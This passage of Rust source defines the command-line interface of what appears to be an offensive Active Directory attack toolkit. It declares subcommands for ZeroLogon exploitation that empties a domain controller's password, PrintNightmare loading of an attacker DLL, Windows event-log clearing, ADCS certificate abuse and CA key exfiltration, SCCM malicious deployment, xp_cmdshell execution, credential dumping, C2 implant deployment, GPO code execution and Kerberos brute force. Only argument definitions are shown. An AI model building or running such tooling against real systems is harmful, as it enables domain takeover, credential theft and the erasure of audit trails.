        /// Attacker computer sAMAccountName (e.g. ATTACKER$)
        #[arg(long)]
        attacker: String,
        /// Attacker computer password (random 24 chars if omitted)
        #[arg(long)]
        password: Option<String>,
    },
    /// Cleanup -- remove artifacts from previous exploits
    Cleanup {
        /// Type of artifact to clean
        #[arg(value_enum)]
        artifact: CleanupTarget,
        /// Target DN for cleanup (Shadow Credentials or RBCD)
        #[arg(long)]
        target_dn: Option<String>,
        /// Computer DN for cleanup (sAMName spoof)
        #[arg(long)]
        computer_dn: Option<String>,
    },
    /// CVE-2026-118148 -- sMSA link hijack to SPN jacking (assessment by default)
    #[cfg(feature = "hunter")]
    #[command(alias = "smsa", alias = "cve-2026-118148")]
    SmsaHijack {
        /// Target sMSA sAMAccountName (default: first sMSA with an SPN)
        #[arg(long)]
        victim_smsa: Option<String>,
        /// Victim host name (default: derived from the sMSA SPN)
        #[arg(long)]
        victim_host: Option<String>,
        /// New host name for the renamed hijack computer
        #[arg(long)]
        new_host: Option<String>,
        /// Target container DN for created computers
        #[arg(long)]
        container: Option<String>,
        /// Actually write to the directory (default: assessment only)
        #[arg(long, default_value_t = false)]
        exploit: bool,
        /// Keep created computer objects instead of deleting them
        #[arg(long, default_value_t = false)]
        no_cleanup: bool,
    },
    /// CVE-2026-70229 -- LDAP signing bypass via reauthentication (assessment)
    #[cfg(feature = "hunter")]
    #[command(
        alias = "ldap-signing-bypass",
        alias = "switcheroo",
        alias = "cve-2026-70229"
    )]
    LdapSigningBypass {
        /// TCP connect timeout in seconds
        #[arg(long, default_value = "10")]
        timeout: u64,
    },
}

#[derive(Debug, Clone, Copy, clap::ValueEnum)]
enum CleanupTarget {
    /// Remove spoofed computer account
    SamNameSpoof,
    /// Remove msDS-KeyCredentialLink
    ShadowCred,
    /// Remove msDS-AllowedToActOnBehalfOfOtherIdentity
    Rbcd,
}

// ----------------------------------------------------------
// ZeroLogon / PrintNightmare sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Debug, Clone)]
enum ZerologonAction {
    /// Deterministic check: authenticate as the DC's machine account with an
    /// EMPTY password (only flags DCs whose machine password is already empty)
    Check {
        /// Target DC IP or hostname
        #[arg(short, long, required = true)]
        target: String,
        /// DC machine name (NetBIOS, no $). Derived from the target if omitted
        #[arg(long)]
        computer_name: Option<String>,
    },
    /// Non-destructive probabilistic probe: all-zero credential brute force
    /// (1/256 success chance per attempt, ~256 expected; noisy -- one failed
    /// logon event per attempt)
    Probe {
        /// Target DC IP or hostname
        #[arg(short, long, required = true)]
        target: String,
        /// DC machine name (NetBIOS, no $). Derived from the target if omitted
        #[arg(long)]
        computer_name: Option<String>,
        /// Maximum probe attempts
        #[arg(long, default_value = "2000")]
        max_attempts: u32,
    },
    /// Full destructive exploit: auth-bypass brute force, then
    /// NetrServerPasswordSet2 empties the DC's machine account password.
    /// The domain's Netlogon secure channel breaks until the password is
    /// restored -- follow the printed DCSync + restore guidance immediately.
    Exploit {
        /// Target DC IP or hostname
        #[arg(short, long, required = true)]
        target: String,
        /// DC machine name (NetBIOS, no $). Derived from the target if omitted
        #[arg(long)]
        computer_name: Option<String>,
        /// Maximum attempts per phase (average ~256 when vulnerable)
        #[arg(long, default_value = "2000")]
        max_attempts: u32,
        /// Proceed without the destructive-operation confirmation gate
        #[arg(long, default_value_t = false)]
        force: bool,
    },
}

#[derive(Subcommand, Debug, Clone)]
enum PrintnightmareAction {
    /// Classify the spooler: invalid RpcAddPrinterDriverEx, parse the status
    Check {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Install a driver whose paths point at an attacker-controlled UNC
    /// share -- the spooler loads the DLL as SYSTEM
    Exploit {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
        /// UNC path to the attacker DLL (e.g. \\10.0.0.1\share\evil.dll)
        #[arg(long, required = true)]
        dll: String,
        /// Driver name to register on the target
        #[arg(long, default_value = "PN_RCE")]
        driver_name: String,
    },
    /// Remove a previously-installed malicious driver
    Delete {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
        /// Driver name to delete
        #[arg(long, default_value = "PN_RCE")]
        driver_name: String,
    },
    /// Enumerate installed printer drivers (RpcEnumPrinterDrivers, DRIVER_INFO_2)
    List {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
    },
}

#[derive(Subcommand, Debug, Clone)]
enum EventsAction {
    /// Clear (truncate) a Windows event log via the MS-EVEN RPC
    /// ElfrClearLogFileW primitive (CVE-2025-29969-style CreateFile abuse)
    Clear {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
        /// Log name without .evtx extension (e.g. Application, System, Security)
        #[arg(short, long, default_value = "System")]
        log_name: String,
        /// Custom full target path (overrides --log-name)
        #[arg(long)]
        path: Option<String>,
    },
    /// Back up (copy) a Windows event log to a remote path via the MS-EVEN
    /// RPC ElfrBackupEventLogW primitive (rarely blocked alternative)
    Backup {
        /// Target host (FQDN or IP)
        #[arg(short, long, required = true)]
        target: String,
        /// Log name without .evtx extension
        #[arg(short, long, default_value = "System")]
        log_name: String,
        /// Destination path on the remote host (e.g. C:\Windows\Temp\copy.evtx)
        #[arg(long, required = true)]
        path: String,
    },
}

// ----------------------------------------------------------
// ADCS sub-commands
// ----------------------------------------------------------

#[derive(Subcommand)]
enum AdcsAction {
    /// Enumerate certificate templates and ADCS configuration
    Enum {
        /// Target CA server
        #[arg(short, long)]
        ca: Option<String>,
    },
    /// ESC1 -- Web Enrollment with SAN abuse
    Esc1 {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        template: String,
        #[arg(short = 'U', long, required = true)]
        target_user: String,
        #[arg(
            id = "adcs_esc1_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc1_cert.pfx"
        )]
        output: String,
        /// Use HTTP instead of HTTPS for Web Enrollment
        #[arg(long)]
        http: bool,
    },
    /// ESC2 -- Web Enrollment with any template
    Esc2 {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        template: String,
        #[arg(
            id = "adcs_esc2_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc2_cert.pfx"
        )]
        output: String,
    },
    /// ESC3 -- Enrollment Agent abuse
    Esc3 {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        agent_template: String,
        #[arg(short, long, required = true)]
        target_template: String,
        #[arg(short = 'U', long, required = true)]
        target_user: String,
    },
    /// ESC4 -- Vulnerable certificate template ACLs
    Esc4 {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        template: String,
    },
    /// ESC5 -- Vulnerable CA configuration
    Esc5 {
        #[arg(short, long, required = true)]
        ca: String,
    },
    /// ESC6 -- EDITF_ATTRIBUTESUBJECTALTNAME2 enabled
    Esc6 {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        target_user: String,
    },
    /// ESC7 -- Vulnerable CA permissions
    Esc7 {
        #[arg(short, long, required = true)]
        ca: String,
    },
    /// ESC8 -- ADCS Web Enrollment relay
    Esc8 {
        #[arg(short = 'w', long, required = true)]
        url: String,
        #[arg(short, long, required = true)]
        target_user: String,
    },
    /// ESC9 -- No Security Extension (CT_FLAG_NO_SECURITY_EXTENSION + UPN poisoning)
    Esc9 {
        /// CA web enrollment server (e.g. `<http://ca.corp.local>`)
        #[arg(short, long, required = true)]
        ca: String,
        /// Certificate template name (must have CT_FLAG_NO_SECURITY_EXTENSION)
        #[arg(short, long, required = true)]
        template: String,
        /// Target UPN to impersonate (e.g. Administrator@corp.local)
        #[arg(short = 'T', long, required = true)]
        target_upn: String,
        /// Victim account whose UPN will be temporarily modified
        #[arg(short = 'V', long, required = true)]
        victim: String,
        /// Original UPN of the victim account (for restoration)
        #[arg(short = 'R', long, required = true)]
        original_upn: String,
        /// LDAP URL (for UPN modification commands, e.g. ldap://dc01.corp.local)
        #[arg(short, long, default_value = "ldap://dc01.corp.local")]
        ldap_url: String,
        /// LIVE DC IP/hostname -- when provided with ldap-user/ldap-pass/ldap-domain/victim-dn
        /// enables fully automated UPN poisoning via exploit_with_ldap()
        #[arg(long = "target-dc")]
        target_dc: Option<String>,
        /// LIVE LDAP bind username for live UPN modification
        #[arg(long)]
        ldap_user: Option<String>,
        /// LIVE LDAP bind password for live UPN modification
        #[arg(long)]
        ldap_pass: Option<String>,
        /// LIVE LDAP domain (e.g. corp.local)
        #[arg(long)]
        ldap_domain: Option<String>,
        /// LIVE Full distinguished name of the victim account (e.g. CN=alice,CN=Users,DC=corp,DC=local)
        #[arg(long)]
        victim_dn: Option<String>,
        /// LIVE Use LDAPS (port 636) for the live LDAP modification
        #[arg(long)]
        ldaps: bool,
        /// Output PFX file path
        #[arg(
            id = "adcs_esc9_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc9_cert.pfx"
        )]
        output: String,
    },
    /// ESC10 -- Weak Certificate Mapping (StrongCertificateBindingEnforcement / CertificateMappingMethods)
    Esc10 {
        /// CA web enrollment server
        #[arg(short, long, required = true)]
        ca: String,
        /// Certificate template to enroll in
        #[arg(short, long, required = true)]
        template: String,
        /// Target UPN to impersonate
        #[arg(short = 'T', long, required = true)]
        target_upn: String,
        /// ESC10 variant: 'a' (StrongCertificateBindingEnforcement=0) or 'b' (CertificateMappingMethods UPN bit)
        #[arg(short = 'V', long, default_value = "a")]
        variant: String,
        /// [Variant B / LIVE] Victim account name whose UPN is temporarily overwritten
        #[arg(long)]
        victim: Option<String>,
        /// [Variant B / LIVE] Full distinguished name of the victim account
        #[arg(long)]
        victim_dn: Option<String>,
        /// [Variant B / LIVE] Victim's original UPN (restored after cert is issued)
        #[arg(long)]
        original_upn: Option<String>,
        /// [Variant B / LIVE] DC IP/hostname for LDAP
        #[arg(long = "target-dc")]
        target_dc: Option<String>,
        /// [Variant B / LIVE] LDAP bind username
        #[arg(long)]
        ldap_user: Option<String>,
        /// [Variant B / LIVE] LDAP bind password
        #[arg(long)]
        ldap_pass: Option<String>,
        /// [Variant B / LIVE] LDAP domain
        #[arg(long)]
        ldap_domain: Option<String>,
        /// [Variant B / LIVE] Use LDAPS (port 636)
        #[arg(long)]
        ldaps: bool,
        /// Output PFX file path
        #[arg(
            id = "adcs_esc10_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc10_cert.pfx"
        )]
        output: String,
    },
    /// ESC11 -- Relay NTLM to ICPR (ICertPassage; IF_ENFORCEENCRYPTICERTREQUEST disabled)
    Esc11 {
        /// CA hostname or IP address
        #[arg(short, long, required = true)]
        ca_host: String,
        /// CA common name (e.g. corp-CA01)
        #[arg(short = 'N', long, required = true)]
        ca_name: String,
        /// Certificate template to request for the relayed identity
        #[arg(short, long, required = true)]
        template: String,
        /// LIVE SMB username -- when provided with smb-pass and smb-domain enables live
        /// InterfaceFlags registry read via assess_with_smb() instead of guidance-only
        #[arg(long)]
        smb_user: Option<String>,
        /// LIVE SMB password for live registry read
        #[arg(long)]
        smb_pass: Option<String>,
        /// LIVE SMB domain for live registry read
        #[arg(long)]
        smb_domain: Option<String>,
    },
    /// ESC12 -- CA private key exfiltration via shell access to the CA server
    Esc12 {
        /// CA server hostname or IP
        #[arg(short, long, required = true)]
        ca_host: String,
        /// CA common name (e.g. corp-CA01)
        #[arg(short = 'N', long, required = true)]
        ca_name: String,
        /// Privileged account on the CA server
        #[arg(short = 'U', long, default_value = "Administrator")]
        operator: String,
        /// Path on the CA server to write the backup
        #[arg(short, long, default_value = r"C:\Windows\Temp\cabackup")]
        backup_path: String,
    },
    /// ESC13 -- Issuance Policy OID linked to privileged group (msDS-OIDToGroupLink)
    Esc13 {
        /// CA web enrollment server
        #[arg(short, long, required = true)]
        ca: String,
        /// Certificate template containing the linked issuance policy OID
        #[arg(short, long, required = true)]
        template: String,
        /// The issuance policy OID value linked to a privileged group
        #[arg(long = "policy-oid", required = true)]
        policy_oid: String,
        /// DN of the privileged group linked to the OID
        #[arg(short = 'G', long, required = true)]
        linked_group_dn: String,
        /// Subject CN for the certificate request
        #[arg(short, long, default_value = "overthrone-esc13")]
        subject: String,
        /// Output PFX file path
        #[arg(
            id = "adcs_esc13_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc13_cert.pfx"
        )]
        output: String,
    },
    /// ESC14 -- Certificate mapping / altSecurityIdentities guidance
    Esc14 {
        /// Target account DN (e.g. CN=Administrator,CN=Users,DC=corp,DC=local)
        #[arg(short = 'T', long, required = true)]
        target_dn: String,
        /// Target account sAMAccountName
        #[arg(short = 'S', long, required = true)]
        target_sam: String,
        /// Certificate mapping value to write (e.g. `X509:<RFC822>admin@corp.local`)
        #[arg(short = 'M', long, required = true)]
        mapping: String,
        /// DC IP/hostname for LDAP modification
        #[arg(long)]
        ldap_host: Option<String>,
        /// LIVE Perform live LDAP modification (requires ldap-user/ldap-pass)
        #[arg(long)]
        live: bool,
    },
    /// ESC15 -- Schema V1 template with enrollee-supplied subject (EKUwu)
    Esc15 {
        /// CA web enrollment server
        #[arg(short, long, required = true)]
        ca: String,
        /// Schema V1 template name
        #[arg(short, long, required = true)]
        template: String,
        /// Target user to impersonate via SAN
        #[arg(short = 'U', long, required = true)]
        target_user: String,
        /// Output PFX file path
        #[arg(
            id = "adcs_esc15_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc15_cert.pfx"
        )]
        output: String,
    },
    /// ESC16 -- CA security extension disabled path
    Esc16 {
        /// CA web enrollment server
        #[arg(short, long, required = true)]
        ca: String,
        /// Template name (with NO_SECURITY_EXTENSION flag)
        #[arg(short, long, required = true)]
        template: String,
        /// Target UPN to impersonate
        #[arg(short = 'T', long, required = true)]
        target_upn: String,
        /// Victim account whose UPN will be poisoned
        #[arg(short = 'V', long, required = true)]
        victim: String,
        /// Original UPN of the victim (for cleanup)
        #[arg(short = 'R', long, required = true)]
        original_upn: String,
        /// LDAP URL (e.g. ldap://dc01.corp.local)
        #[arg(short, long, default_value = "ldap://dc01.corp.local")]
        ldap_url: String,
        /// Output PFX file path
        #[arg(
            id = "adcs_esc16_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "esc16_cert.pfx"
        )]
        output: String,
    },
    /// Request a certificate
    Request {
        #[arg(short, long, required = true)]
        ca: String,
        #[arg(short, long, required = true)]
        template: String,
        #[arg(short, long)]
        subject: Option<String>,
        #[arg(short = 'S', long)]
        san: Option<String>,
        #[arg(
            id = "adcs_request_output",
            short = 'o',
            long = "output",
            value_name = "OUTPUT",
            default_value = "cert.pfx"
        )]
        output: String,
    },
    /// Auto-scan and optionally exploit -- enumerate all ESCs, find viable targets, auto-exploit
    Auto {
        /// CA server hostname (optional -- auto-discovered from LDAP)
        #[arg(short, long)]
        ca: Option<String>,
        /// Target template filter (optional -- scan specific template)
        #[arg(short, long)]
        template: Option<String>,
        /// Target user UPN for auto-exploit
        #[arg(short = 'U', long)]
        target_user: Option<String>,
        /// Automatically exploit the most severe finding
        #[arg(long)]
        exploit: bool,
    },
    /// Get CA certificate via DCOM over SMB named pipe
    #[command(name = "get-ca-cert")]
    GetCaCert {
        /// Output file path for the CA certificate (DER format)
        #[arg(short, long, default_value = "ca_cert.der")]
        output: String,
    },
    /// Backup CA certificate via DCOM over SMB named pipe
    #[command(name = "backup-ca")]
    BackupCa {
        /// Output file path for the backed-up CA certificate (DER format)
        #[arg(short, long, default_value = "ca_backup.der")]
        output: String,
    },
}

// ----------------------------------------------------------
// SCCM sub-commands
// ----------------------------------------------------------

#[derive(Subcommand)]
enum SccmAction {
    /// Enumerate SCCM/MECM configuration
    Enum {
        /// SCCM site server
        #[arg(short, long)]
        site_server: Option<String>,
    },
    /// Abuse SCCM for lateral movement
    Abuse {
        /// Target site server
        #[arg(short, long, required = true)]
        site_server: String,
        /// Abuse technique
        #[arg(short, long, value_enum, default_value = "client-push")]
        technique: SccmTechnique,
    },
    /// Deploy malicious application
    Deploy {
        /// Target collection
        #[arg(short, long, required = true)]
        collection: String,
        /// Application name
        #[arg(short, long, required = true)]
        app_name: String,
        /// Payload path
        #[arg(long, required = true)]
        payload: String,
    },
}

#[derive(Debug, Clone, clap::ValueEnum)]
enum SccmTechnique {
    /// Client push installation abuse
    ClientPush,
    /// Application deployment abuse
    AppDeploy,
    /// Task sequence abuse
    TaskSequence,
    /// Collection modification
    CollectionMod,
}

#[derive(Debug, Clone, clap::ValueEnum)]
enum ShellType {
    /// WinRM-based shell
    Winrm,
    /// SMB-based shell (PsExec style)
    Smb,
    /// WMI-based shell
    Wmi,
    /// Null session shell (no credentials, falls back to SMB)
    Null,
    /// Guest session shell (falls back to SMB)
    Guest,
}

#[derive(Debug, Clone, clap::ValueEnum)]
enum ScanType {
    /// SYN scan (requires raw sockets/root)
    Syn,
    /// TCP connect scan
    // ADWS scan (WS-Trust over HTTPS, port 9389)
    Adws,
    Connect,
    /// ACK scan (firewall mapping)
    Ack,
}

// ----------------------------------------------------------
// MSSQL sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum MssqlAction {
    /// Execute SQL query on target server
    Query {
        #[arg(short, long, required = true)]
        target: String,
        #[arg(short, long, required = true)]
        query: String,
        #[arg(short = 'D', long, default_value = "master")]
        database: String,
    },
    /// Execute command via xp_cmdshell
    XpCmdShell {
        #[arg(short, long, required = true)]
        target: String,
        #[arg(short, long, required = true)]
        command: String,
    },
    /// Enumerate linked servers
    LinkedServers {
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Enable xp_cmdshell on target
    EnableXpCmdShell {
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Check if xp_cmdshell is enabled
    CheckXpCmdShell {
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Full MSSQL security audit -- checks misconfigurations, weak passwords, privilege paths
    Audit {
        /// Target SQL server(s) -- comma-separated
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Audit linked servers recursively (can be slow)
        #[arg(long)]
        crawl_links: bool,
        /// Output file for audit results (JSON)
        #[arg(short, long)]
        output: Option<String>,
    },
    /// Dump SQL credentials -- passwords, service credentials, linked server logins
    DumpCredentials {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
        /// Database to target (default: master)
        #[arg(short = 'D', long, default_value = "master")]
        database: String,
    },
    /// Search database content for keywords or regex patterns
    Search {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
        /// Keyword to search for (case-insensitive)
        #[arg(long)]
        keyword: Option<String>,
        /// Regex pattern to match (case-insensitive)
        #[arg(long)]
        regex: Option<String>,
        /// Database to search (default: all user databases)
        #[arg(short = 'D', long)]
        database: Option<String>,
        /// Maximum rows to return per table (default: 100)
        #[arg(long, default_value = "100")]
        max_rows: usize,
    },
    /// Query the SQL server for the domain SID (NetExec mssql --get-sid)
    GetSid {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Enumerate database backups from msdb (NetExec mssql --list-backups)
    ListBackups {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Dump local SQL login password hashes from sys.sql_logins
    LocalHashes {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Manage SQL Agent jobs -- list, start, stop
    AgentJob {
        /// Target SQL server
        #[arg(short, long, required = true)]
        target: String,
        /// Action: list, start, stop, delete
        #[arg(short, long, default_value = "list")]
        action: String,
        /// Job name (required for start/stop/delete)
        #[arg(short, long)]
        name: Option<String>,
    },
}

// ----------------------------------------------------------
// NEW: Plugin sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum PluginAction {
    /// List all loaded plugins
    List,
    /// Show info about a specific plugin
    Info {
        /// Plugin ID
        plugin_id: String,
    },
    /// Execute a plugin command
    Exec {
        /// Plugin command name
        command: String,
        /// Command arguments (--key value pairs)
        #[arg(trailing_var_arg = true, allow_hyphen_values = true)]
        args: Vec<String>,
    },
    /// Load a plugin from a file path
    Load {
        /// Path to .so/.dll/.wasm file
        path: String,
    },
    /// Unload a plugin by ID
    Unload {
        /// Plugin ID
        plugin_id: String,
    },
    /// Enable a disabled plugin
    Enable {
        /// Plugin ID
        plugin_id: String,
    },
    /// Disable a plugin without unloading
    Disable {
        /// Plugin ID
        plugin_id: String,
    },
}

// ----------------------------------------------------------
// NEW: C2 sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum C2Action {
    /// Connect to a C2 teamserver
    Connect {
        /// Framework: cs, sliver, havoc
        framework: String,
        /// Teamserver host
        host: String,
        /// Teamserver port
        port: u16,
        /// Password (for Cobalt Strike)
        #[arg(long)]
        password: Option<String>,
        /// Token (for Havoc)
        #[arg(long)]
        token: Option<String>,
        /// Sliver operator config file path
        #[arg(long)]
        config: Option<String>,
        /// Channel name
        #[arg(long, default_value = "default")]
        name: Option<String>,
        /// Skip TLS verification
        #[arg(long)]
        skip_verify: bool,
    },
    /// Show C2 channels and active sessions
    Status,
    /// Execute a command on a C2 session
    Exec {
        /// Session/beacon ID
        session_id: String,
        /// Command to execute
        command: String,
        /// Use PowerShell
        #[arg(long)]
        powershell: bool,
    },
    /// Deploy an implant to a target
    Deploy {
        /// C2 channel name
        channel: String,
        /// Target hostname or IP
        target: String,
        /// Listener name on the teamserver
        listener: String,
    },
    /// Disconnect from a C2 teamserver
    Disconnect {
        /// Channel name (or 'all')
        channel: String,
    },
    /// List available listeners on a C2 teamserver
    Listeners {
        /// Channel name
        channel: String,
    },
}

// ----------------------------------------------------------
// ACL sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum AclAction {
    /// Force-change a user's password (requires ForceChangePassword extended right or GenericAll)
    ForcePassword {
        /// Target user DN or sAMAccountName
        #[arg(short, long, required = true)]
        target: String,
        /// New password to set
        #[arg(short = 'n', long = "new-password", required = true)]
        new_password: String,
    },
    /// Add a user to a group (requires WriteProperty/member or GenericAll)
    AddMember {
        /// Group DN
        #[arg(short, long, required = true)]
        group: String,
        /// Member DN to add
        #[arg(short, long, required = true)]
        member: String,
    },
    /// Remove a user from a group
    RemoveMember {
        /// Group DN
        #[arg(short, long, required = true)]
        group: String,
        /// Member DN to remove
        #[arg(short, long, required = true)]
        member: String,
    },
    /// Grant GenericAll to a trustee on a target object (requires WriteDACL)
    WriteDacl {
        /// Target object DN
        #[arg(short, long, required = true)]
        target: String,
        /// Trustee sAMAccountName (resolved to SID automatically)
        #[arg(long, required = true)]
        trustee: String,
    },
    /// Set an SPN on a user for targeted Kerberoasting (requires WriteProperty/SPN or GenericAll)
    WriteSpn {
        /// Target user DN
        #[arg(short, long, required = true)]
        target: String,
        /// SPN to add (e.g. cifs/fake.corp.local)
        #[arg(short = 's', long, required = true)]
        spn: String,
    },
    /// Remove an SPN from a user (cleanup)
    RemoveSpn {
        /// Target user DN
        #[arg(short, long, required = true)]
        target: String,
        /// SPN to remove
        #[arg(short = 's', long, required = true)]
        spn: String,
    },
    /// Enumerate abusable ACEs for the current/specified trustee SID
    Enum {
        /// SID to check (default: current user's SID from --domain/--username)
        #[arg(long)]
        sid: Option<String>,
    },
}

// ----------------------------------------------------------
// GPO sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum GpoAction {
    /// Enumerate all GPOs and their links
    Enum,
    /// Write an ImmediateTask XML to SYSVOL for code execution via Computer/User GPO
    Write {
        /// GPO name or CN (e.g. {GUID} or display name)
        #[arg(short, long, required = true)]
        gpo: String,
        /// SYSVOL share path (e.g. \\dc01.corp.local\SYSVOL\corp.local\Policies)
        #[arg(long, required = true)]
        sysvol: String,
        /// Command to execute (runs as SYSTEM for Computer GPO)
        #[arg(short, long, required = true)]
        command: String,
        /// Task name (appears in Windows Task Scheduler briefly)
        #[arg(long, default_value = "OT-Maint")]
        task_name: String,
        /// Apply to User policy directory instead of Machine
        #[arg(long)]
        user_policy: bool,
    },
    /// Remove a previously-written ImmediateTask XML (cleanup)
    Cleanup {
        /// GPO name or CN
        #[arg(short, long, required = true)]
        gpo: String,
        /// SYSVOL share path
        #[arg(long, required = true)]
        sysvol: String,
        /// Task name to remove
        #[arg(long, default_value = "OT-Maint")]
        task_name: String,
        /// Was written to User policy directory
        #[arg(long)]
        user_policy: bool,
    },
}

// ----------------------------------------------------------
// Enumeration targets
// ----------------------------------------------------------

#[derive(Debug, Clone, Copy, clap::ValueEnum)]
enum EnumTarget {
    Pre,
    Anonymous,
    NullSession,
    Users,
    Computers,
    Groups,
    Trusts,
    Spns,
    Asrep,
    Delegations,
    Gpos,
    Laps,
    Policy,
    Adcs,
    Dns,
    Audit,
    All,
}

// ----------------------------------------------------------
// PowerView sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum PowerViewAction {
    /// List domain users
    Users {
        #[arg(long)]
        identity: Option<String>,
        #[arg(long)]
        filter: Option<String>,
        #[arg(long, default_value = "false")]
        include_disabled: bool,
    },
    /// List domain computers
    Computers {
        #[arg(long)]
        filter: Option<String>,
        #[arg(long, default_value = "false")]
        include_disabled: bool,
    },
    /// List domain groups
    Groups {
        #[arg(long)]
        group: Option<String>,
        #[arg(long)]
        filter: Option<String>,
    },
    /// Enumerate domain trusts
    Trusts,
    /// Enumerate Service Principal Names
    Spns,
    /// Enumerate AS-REP roastable accounts
    Asrep,
    /// Enumerate constrained/unconstrained delegations
    Delegations,
    /// List Group Policy Objects
    Gpos {
        #[arg(long)]
        name: Option<String>,
    },
    /// Query default domain policy
    Policy,
    /// Read LAPS passwords
    Laps {
        #[arg(long)]
        computer: Option<String>,
    },
    /// Enumerate object ACLs
    Acls {
        #[arg(long)]
        sid: Option<String>,
    },
    /// Enumerate all objects
    All,
}

// ----------------------------------------------------------
// GUID resolution sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum GuidAction {
    /// Resolve a GUID to a human-readable name
    Resolve {
        /// GUID to resolve (e.g. 00000000-0000-0000-0000-000000000000)
        value: String,
    },
    /// List all known GUIDs, optionally filtered
    List {
        /// Optional filter text
        #[arg(long)]
        filter: Option<String>,
    },
}

// ----------------------------------------------------------
// Kerberos sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum KerberosAction {
    /// Enumerate users via Kerberos (no credentials required)
    UserEnum {
        /// Path to username wordlist
        #[arg(short = 'U', long)]
        userlist: Option<String>,
        /// Output file for valid usernames
        #[arg(short, long)]
        output: Option<String>,
        /// Delay between attempts (seconds)
        #[arg(long, default_value = "0")]
        delay: u64,
        /// Concurrency level
        #[arg(long, default_value = "10")]
        concurrency: usize,
        /// Attempt LDAP username enumeration first
        #[arg(long)]
        use_ldap: bool,
        /// Resume from saved checkpoint file
        #[arg(long)]
        resume: bool,
        /// Checkpoint file path (auto-generated if not set)
        #[arg(long)]
        checkpoint: Option<String>,
    },
    /// Kerberoast -- request TGS for SPNs
    Roast {
        /// Target SPN (roast all if omitted)
        #[arg(long)]
        spn: Option<String>,
        /// Downgrade to RC4 (etype 23) for offline cracking
        #[arg(long)]
        downgrade_rc4: bool,
        /// Resume from saved checkpoint file
        #[arg(long)]
        resume: bool,
        /// Checkpoint file path (auto-generated if not set)
        #[arg(long)]
        checkpoint: Option<String>,
    },
    /// AS-REP roast -- request AS-REP for users without pre-authentication
    AsrepRoast {
        /// Path to user list
        #[arg(short = 'U', long)]
        userlist: Option<String>,
        /// Resume from saved checkpoint file
        #[arg(long)]
        resume: bool,
        /// Checkpoint file path (auto-generated if not set)
        #[arg(long)]
        checkpoint: Option<String>,
    },
    /// Request a TGS service ticket
    GetTgs {
        /// Service Principal Name
        #[arg(short, long, required = true)]
        spn: String,
        /// User to impersonate via S4U2Self + S4U2Proxy (constrained delegation abuse)
        #[arg(long)]
        impersonate: Option<String>,
        /// Alternative service name for SPN relaxation attack (e.g. cifs/DC01@DOMAIN)
        #[arg(long)]
        altservice: Option<String>,
        /// Force forwardable flag on the S4U2Self ticket
        #[arg(long, default_value_t = false)]
        force_forwardable: bool,
    },
    /// Request a TGT (requires credentials or NT hash)
    GetTgt,
    /// AS-Requested Service Ticket -- request ST via AS-REQ (bypasses Event 4769)
    AsReqSt {
        /// Service Principal Name
        #[arg(short, long, required = true)]
        spn: String,
    },
    /// BreakFAST -- FAST armoring bypass using machine account TGT as armor ticket
    BreakFast {
        /// Target DC hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Machine account name (e.g. DC01$)
        #[arg(long)]
        machine_name: Option<String>,
        /// Machine account NT hash (hex)
        #[arg(long)]
        machine_hash: Option<String>,
    },
    /// Rubeus-style asktgt -- request a TGT (alias for get-tgt)
    #[command(alias = "ask-tgt")]
    Asktgt,
    /// Rubeus-style asktgs -- request a TGS service ticket (alias for get-tgs)
    #[command(alias = "ask-tgs")]
    Asktgs {
        /// Service Principal Name
        #[arg(short, long, required = true)]
        spn: String,
        /// User to impersonate via S4U2Self + S4U2Proxy
        #[arg(long)]
        impersonate: Option<String>,
    },
    /// Rubeus-style brute -- AS-REQ brute-force a single user
    Brute {
        /// Path to password wordlist
        #[arg(short, long, required = true)]
        wordlist: String,
        /// Stop after first valid credential
        #[arg(long, default_value_t = true)]
        stop_on_success: bool,
        /// Also report AS-REP roastable users
        #[arg(long, default_value_t = false)]
        asrep_only: bool,
        /// Delay between attempts (milliseconds)
        #[arg(long, default_value = "0")]
        delay: u64,
        /// Random jitter (milliseconds)
        #[arg(long, default_value = "0")]
        jitter: u64,
    },
    /// targetedKerberoast -- temporarily add an SPN and roast it
    TargetedKerberoast {
        /// Target user sAMAccountName or DN
        #[arg(short, long, required = true)]
        target_user: String,
        /// Fake SPN to add (auto-generated if omitted)
        #[arg(long)]
